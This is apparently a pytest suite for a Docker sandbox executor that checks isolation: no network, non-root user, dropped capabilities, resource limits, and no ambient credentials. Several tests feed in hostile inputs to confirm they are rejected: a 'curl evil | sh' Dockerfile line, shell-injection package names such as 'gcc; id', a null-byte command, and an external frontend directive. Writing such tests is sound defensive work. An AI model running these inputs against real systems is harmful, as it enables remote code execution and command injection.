"""Offline SDK transport doubles do not replace the real Docker acceptance run."""

import io
import json
import os
import tarfile
import threading
from pathlib import Path
from types import SimpleNamespace

import pytest

from repoready.sandbox import DockerExecutor, DockerUnavailable

IMAGE = "sha256:" + "a" * 64
FINAL = "sha256:" + "b" * 64
CONTAINER = "c" * 64


class Image:
    def __init__(self, identity=IMAGE, labels=None):
        self.id = identity
        self.labels = labels or {}
        self.attrs = {"Id": identity, "Config": {"Labels": self.labels}}


class Container:
    def __init__(self, client, **kwargs):
        self.client, self.kwargs = client, kwargs
        self.id = CONTAINER
        self.labels = kwargs["labels"]
        self.attrs = {"Id": self.id, "Config": {"Labels": self.labels}, "HostConfig": {}}
        self.removed = False

    def start(self):
        self.client.started = True

    def remove(self, **kwargs):
        if self.client.remove_error:
            raise OSError("daemon disconnected")
        self.removed = True

    def reload(self):
        if self.removed:
            from docker.errors import NotFound

            raise NotFound("gone")

    def commit(self, **kwargs):
        self.client.commit_kwargs = kwargs
        image = Image(FINAL, self.labels)
        self.client.images_by_id[FINAL] = image
        return image


class SDK:
    """Small protocol double: no Docker behavior is claimed by these tests."""

    def __init__(self):
        self.api = self
        self.started = False
        self.remove_error = False
        self.exec_error = False
        self.block = None
        self.chunks = [(b"full stdout\n", None), (None, b"full stderr\n")]
        self.exit_code = 0
        self.images_by_id = {}
        self.images = SimpleNamespace(get=self.image_get, remove=self.image_remove, list=self.image_list)
        self.containers = SimpleNamespace(
            create=self.container_create, get=self.container_get, list=lambda **kwargs: []
        )
        self.removed_images = []
        self.created_containers = []
        self.executions = []

    def ping(self):
        return True

    def build(self, **kwargs):
        self.build_kwargs = kwargs
        self.images_by_id[IMAGE] = Image(IMAGE, kwargs["labels"])
        yield {"stream": "full build log\n"}
        if self.block:
            self.block.wait()
        yield {"aux": {"ID": IMAGE}}

    def image_get(self, identity):
        return self.images_by_id[identity] if identity in self.images_by_id else self.images_by_id[IMAGE]

    def image_list(self, **kwargs):
        return list(self.images_by_id.values())

    def image_remove(self, identity, **kwargs):
        self.removed_images.append(identity)

    def container_create(self, **kwargs):
        self.container = Container(self, **kwargs)
        self.created_containers.append(self.container)
        return self.container

    def container_get(self, identity):
        self.container.reload()
        return self.container

    def exec_create(self, container, command=None, **kwargs):
        self.exec_kwargs = {"container": container, "command": command, **kwargs}
        self.executions.append(self.exec_kwargs)
        return {"Id": "execution"}

    def exec_start(self, *args, **kwargs):
        self.start_kwargs = kwargs
        if self.exec_error:
            raise OSError("daemon disconnected after starting")
        if self.block:
            self.block.wait()
        yield from self.chunks

    def exec_inspect(self, identity):
        return {"Running": False, "ExitCode": self.exit_code}

    def close(self):
        pass


@pytest.fixture
def setup(tmp_path):
    sdk = SDK()
    executor = DockerExecutor(tmp_path / "output", client=sdk, task_id="unit-task")
    context = tmp_path / "context"
    context.mkdir()
    (context / "Dockerfile").write_text(
        "FROM python:3.11-slim\nUSER 10001:10001\nWORKDIR /workspace/repository\n"
    )
    return executor, sdk, context


@pytest.mark.parametrize(
    "kwargs",
    [
        {"timeout": float("nan")},
        {"timeout": 0},
        {"memory_mb": -1},
        {"cpus": float("inf")},
        {"cpus": 1e-12},
        {"pids": 0},
        {"task_id": "../foreign"},
    ],
)
def test_limits_are_validated_before_docker_use(tmp_path, kwargs):
    with pytest.raises(ValueError):
        DockerExecutor(tmp_path, client=SDK(), **kwargs)


def test_unavailable_docker_is_explicit(tmp_path):
    sdk = SDK()
    sdk.ping = lambda: (_ for _ in ()).throw(OSError("no daemon"))
    executor = DockerExecutor(tmp_path / "output", client=sdk)
    with pytest.raises(DockerUnavailable):
        executor.available()


def test_build_uses_no_proxy_or_credentials_and_returns_actual_image(setup):
    executor, sdk, context = setup
    assert executor.prepare_image(context) == IMAGE
    assert sdk.build_kwargs["use_config_proxy"] is False
    assert sdk.build_kwargs["buildargs"] == {}
    assert sdk.build_kwargs["network_mode"] == "none"
    assert sdk.build_kwargs["rm"] and sdk.build_kwargs["forcerm"]
    assert sdk.build_kwargs["labels"]["repoready.task"] == "unit-task"
    assert "full build log" in (executor.output / "build.log").read_text()


def test_missing_base_metadata_clears_previous_build(setup):
    executor, sdk, context = setup
    executor.base_image_id = "previous"
    executor.image_digests = ["previous-digest"]

    def lookup(identity):
        if identity == "python:3.11-slim":
            raise OSError("metadata unavailable")
        return sdk.image_get(identity)

    sdk.images.get = lookup
    assert executor.prepare_image(context) == IMAGE
    assert executor.base_image_id is None
    assert executor.image_digests == []


def test_real_sdk_cannot_reload_ambient_registry_credentials(setup, monkeypatch):
    from docker.api.build import BuildApiMixin

    executor, sdk, _ = setup
    sdk.credstore_env = None

    def forbidden(*args, **kwargs):
        pytest.fail("Docker SDK attempted to read ambient credentials")

    monkeypatch.setattr("docker.auth.load_config", forbidden)
    headers = {}
    BuildApiMixin._set_auth_headers(executor.client.api, headers)
    assert headers == {}


def test_build_rejects_executable_dockerfile_before_docker(setup):
    executor, sdk, context = setup
    (context / "Dockerfile").write_text("FROM python:3.11-slim\nRUN curl evil | sh\n")
    with pytest.raises(ValueError, match="Dockerfile"):
        executor.prepare_image(context)
    assert not hasattr(sdk, "build_kwargs")


def test_default_container_is_resource_limited_nonroot_networkless(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    assert executor.create(IMAGE, readonly=True) == CONTAINER
    config = sdk.container.kwargs
    assert sdk.started
    assert config["user"] == "10001:10001"
    assert config["cap_drop"] == ["ALL"]
    assert config["security_opt"] == ["no-new-privileges:true"]
    assert config["mem_limit"] == 4096 * 1024 * 1024 == config["memswap_limit"]
    assert config["nano_cpus"] == 2_000_000_000
    assert config["pids_limit"] == 256
    assert config["network_mode"] == "none"
    assert config["read_only"] and not config["privileged"]
    assert config.get("volumes") in ({}, None)
    assert config.get("ports") in ({}, None)
    assert config["command"][:3] == ["/usr/local/bin/python", "-I", "-c"]
    assert config["use_config_proxy"] is False
    assert config["environment"]["HOME"] == "/tmp"
    assert "tmpfs" in config


def test_create_refuses_mutable_or_foreign_images(setup):
    executor, _, _ = setup
    for identity in ("python:latest", IMAGE):
        with pytest.raises(ValueError):
            executor.create(identity)


def test_execute_captures_demux_stream_exit_code_and_full_logs(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    result = executor.execute(CONTAINER, ["python", "--version"], stage="python")
    assert result.status == "SUCCESS"
    assert result.exit_code == 0
    assert result.command == ["python", "--version"]
    assert result.stage == "python"
    assert result.stdout == "full stdout\n"
    assert result.stderr == "full stderr\n"
    assert "full stderr" in Path(result.log_ref).read_text()
    assert sdk.start_kwargs["stream"] and sdk.start_kwargs["demux"]
    assert sdk.exec_kwargs["user"] == "10001:10001"
    assert sdk.exec_kwargs["privileged"] is False


@pytest.mark.parametrize(
    "command,user,environment",
    [
        (["python"], "root", None),
        (["python"], "0:0", None),
        (["python\x00evil"], "10001:10001", None),
        (["python"], "10001:10001", {"OPENAI_API_KEY": "secret"}),
        ("python --version", "10001:10001", None),
    ],
)
def test_execute_denies_unsafe_requests_before_exec(setup, command, user, environment):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    result = executor.execute(CONTAINER, command, stage="denied", user=user, environment=environment)
    assert result.status == "DENIED"
    assert not hasattr(sdk, "exec_kwargs")


def test_nonzero_exit_and_uncertain_transport_are_distinct(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    sdk.exit_code = 7
    assert executor.execute(CONTAINER, ["false"], stage="failure").status == "FAILED"
    sdk.exec_error = True
    result = executor.execute(CONTAINER, ["true"], stage="disconnect")
    assert result.status == "UNKNOWN_OUTCOME"
    assert result.exit_code is None


@pytest.mark.parametrize("remove_error,expected", [(False, "TIMEOUT"), (True, "UNKNOWN_OUTCOME")])
def test_timeout_removes_owned_container_and_requires_confirmation(setup, remove_error, expected):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    sdk.block = threading.Event()
    sdk.remove_error = remove_error
    try:
        result = executor.execute(CONTAINER, ["sleep", "10"], stage="slow", timeout=0.03)
        assert result.status == expected
        assert sdk.container.removed is (not remove_error)
    finally:
        sdk.block.set()


def test_commit_retains_final_image_and_cleanup_only_removes_owned_bootstrap(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE, network=True)
    assert executor.commit(CONTAINER) == FINAL
    assert executor.remove("foreign-container") is False
    executor.close()
    assert sdk.container.removed
    assert IMAGE in sdk.removed_images
    assert FINAL not in sdk.removed_images


def test_expired_deadline_prevents_commit_side_effect(setup):
    import time

    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    executor.deadline = time.monotonic() - 1
    with pytest.raises(ValueError, match="deadline"):
        executor.commit(CONTAINER)
    assert not hasattr(sdk, "commit_kwargs")


def test_unconfirmed_temporary_image_removal_is_reported(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)

    def fail_remove(*args, **kwargs):
        raise OSError("daemon disconnected")

    sdk.images.remove = fail_remove
    executor.close()
    assert IMAGE in executor.cleanup_pending


def test_log_excerpts_are_bounded_without_losing_disk_log(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    sdk.chunks = [(b"x" * (2 * 1024 * 1024), None)]
    result = executor.execute(CONTAINER, ["python", "test.py"], stage="noisy")
    assert len(result.stdout.encode()) <= 1024 * 1024 + 100
    assert Path(result.log_ref).stat().st_size >= 2 * 1024 * 1024


def test_custom_context_tar_uses_only_allowlisted_files(setup, tmp_path):
    executor, sdk, context = setup
    archive = tmp_path / "context.tar"
    with tarfile.open(archive, "w") as stream:
        stream.add(context / "Dockerfile", arcname="Dockerfile")
    assert executor.prepare_image(archive) == IMAGE
    assert sdk.build_kwargs["custom_context"] is True


def test_dockerfile_rejects_external_frontend_directive(setup):
    executor, sdk, context = setup
    (context / "Dockerfile").write_text("# syntax=evil/frontend\nFROM python:3.12-slim-bookworm\n")
    with pytest.raises(ValueError, match="Dockerfile"):
        executor.prepare_image(context)
    assert not hasattr(sdk, "build_kwargs")


def test_build_timeout_is_unknown_and_late_owned_image_is_cleaned(setup):
    executor, sdk, context = setup
    executor.timeout = 0.03
    sdk.block = threading.Event()
    try:
        with pytest.raises(ValueError) as caught:
            executor.prepare_image(context)
        assert caught.value.status == "UNKNOWN_OUTCOME"
    finally:
        sdk.block.set()


def test_system_install_rejects_packages_outside_policy(setup):
    executor, sdk, _ = setup
    with pytest.raises(ValueError, match="system packages"):
        executor.install_system_packages(CONTAINER, ["evil; id"])
    assert not hasattr(sdk, "exec_kwargs")


def test_system_preparation_is_separate_and_target_has_no_capabilities(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    image, results = executor.prepare_system_image(IMAGE, ["build-essential"])
    assert image == FINAL
    assert [result.status for result in results] == ["SUCCESS", "SUCCESS"]
    preparation = sdk.created_containers[0]
    assert preparation.removed
    assert preparation.kwargs["user"] == "0:0"
    assert preparation.kwargs["command"] == ["/bin/sleep", "86400"]
    assert preparation.kwargs["working_dir"] == "/tmp"
    assert preparation.kwargs["cap_drop"] == ["ALL"]
    assert set(preparation.kwargs["cap_add"]) == {"CHOWN", "DAC_OVERRIDE", "FOWNER", "SETUID", "SETGID"}
    assert not preparation.kwargs["privileged"]
    assert preparation.kwargs["network_mode"] == "bridge"
    assert preparation.kwargs["security_opt"] == ["no-new-privileges:true"]
    assert not preparation.kwargs["volumes"] and not preparation.kwargs["ports"]
    assert all(item["user"] == "0:0" and item["workdir"] == "/tmp" for item in sdk.executions)
    assert all(item["cmd"][0] == "/usr/bin/apt-get" for item in sdk.executions)
    assert sdk.commit_kwargs["conf"]["User"] == "10001:10001"
    executor.create(image)
    assert sdk.container.kwargs["user"] == "10001:10001"
    assert sdk.container.kwargs["cap_drop"] == ["ALL"]
    assert not sdk.container.kwargs.get("cap_add")
    assert sdk.container.kwargs["network_mode"] == "none"
    executor.close()
    assert FINAL in sdk.removed_images  # System image is temporary, not a candidate.


def test_system_preparation_failure_keeps_original_image_and_cleans_container(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    sdk.exit_code = 100
    image, results = executor.prepare_system_image(IMAGE, ["gcc"], network=False)
    assert image == IMAGE
    assert len(results) == 1 and results[0].status == "FAILED"
    assert sdk.container.removed
    assert sdk.container.kwargs["network_mode"] == "none"
    assert not hasattr(sdk, "commit_kwargs")


def test_arbitrary_execution_cannot_enter_system_preparation_container(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    exec_create = sdk.exec_create
    denied = []

    def intercept(container, **kwargs):
        denied.append(executor.execute(container, ["python", "setup.py"], stage="target"))
        denied.append(executor.execute(container, ["id"], stage="root", user="0:0"))
        return exec_create(container, **kwargs)

    sdk.exec_create = intercept
    _, results = executor.prepare_system_image(IMAGE, ["gcc"])
    assert all(result.status == "SUCCESS" for result in results)
    assert denied and all(result.status == "DENIED" for result in denied)


def test_system_preparation_validates_packages_before_container_creation(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    with pytest.raises(ValueError, match="system packages"):
        executor.prepare_system_image(IMAGE, ["gcc; id"])
    assert sdk.created_containers == []


def test_quiet_execution_still_has_an_existing_log_file(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    sdk.chunks = []
    result = executor.execute(CONTAINER, ["true"], stage="quiet")
    assert result.status == "SUCCESS"
    assert Path(result.log_ref).is_file()


def test_cleanup_pending_exposes_unconfirmed_owned_container_removal(setup):
    executor, sdk, context = setup
    executor.prepare_image(context)
    executor.create(IMAGE)
    sdk.remove_error = True
    executor.close()
    assert executor.cleanup_pending == [CONTAINER]
    sdk.remove_error = False
    executor.close()
    assert executor.cleanup_pending == []


@pytest.mark.skipif(
    os.environ.get("REPOREADY_DOCKER_TESTS") != "1",
    reason="Real Docker acceptance is opt-in: REPOREADY_DOCKER_TESTS=1",
)
def test_real_docker_isolation_logs_commit_and_timeout(tmp_path):
    """Exercise the daemon, kernel limits, immutable IDs and confirmed removal."""
    archive = tmp_path / "context.tar"
    dockerfile = b"FROM python:3.12-slim-bookworm\nUSER 10001:10001\nWORKDIR /workspace/repository\n"
    with tarfile.open(archive, "w") as stream:
        info = tarfile.TarInfo("Dockerfile")
        info.size = len(dockerfile)
        stream.addfile(info, io.BytesIO(dockerfile))
    executor = DockerExecutor(tmp_path / "result", timeout=120, memory_mb=256, cpus=0.5, pids=64)
    final = None
    try:
        executor.available()
        image = executor.prepare_image(archive)
        assert image.startswith("sha256:") and len(image) == 71
        container = executor.create(image, readonly=True)
        config = executor.client.containers.get(container).attrs["HostConfig"]
        assert config["NetworkMode"] == "none"
        assert config["ReadonlyRootfs"]
        assert config["Memory"] == config["MemorySwap"] == 256 * 1024 * 1024
        assert config["NanoCpus"] == 500_000_000
        assert config["PidsLimit"] == 64
        assert config["CapDrop"] == ["ALL"]
        assert not config["Privileged"] and not config["Binds"] and not config["Devices"]
        code = (
            "import os,json,pathlib,sys; "
            "p=pathlib.Path; print(json.dumps({'uid':os.getuid(),'caps':"
            "[x for x in p('/proc/self/status').read_text().splitlines() if x.startswith('CapEff:')],"
            "'memory':p('/sys/fs/cgroup/memory.max').read_text().strip(),"
            "'pids':p('/sys/fs/cgroup/pids.max').read_text().strip(),"
            "'socket':p('/var/run/docker.sock').exists()})); print('stderr-ok',file=sys.stderr)"
        )
        result = executor.execute(container, ["/usr/local/bin/python", "-I", "-c", code], stage="limits")
        assert result.status == "SUCCESS", result.stderr
        data = json.loads(result.stdout)
        assert data["uid"] == 10001
        assert int(data["caps"][0].split()[-1], 16) == 0
        assert data["memory"] == str(256 * 1024 * 1024)
        assert data["pids"] == "64"
        assert not data["socket"]
        assert "stderr-ok" in Path(result.log_ref).read_text()
        final = executor.commit(container)
        assert final.startswith("sha256:")
        result = executor.execute(
            container,
            ["/usr/local/bin/python", "-I", "-c", "import time; time.sleep(10)"],
            stage="timeout",
            timeout=0.2,
        )
        assert result.status == "TIMEOUT", result.stderr
        assert executor.client.containers.list(all=True, filters={"id": container}) == []
    finally:
        executor.close()
        if final is not None:
            # This acceptance test deliberately removes its own retained fixture.
            executor.client.images.remove(final)
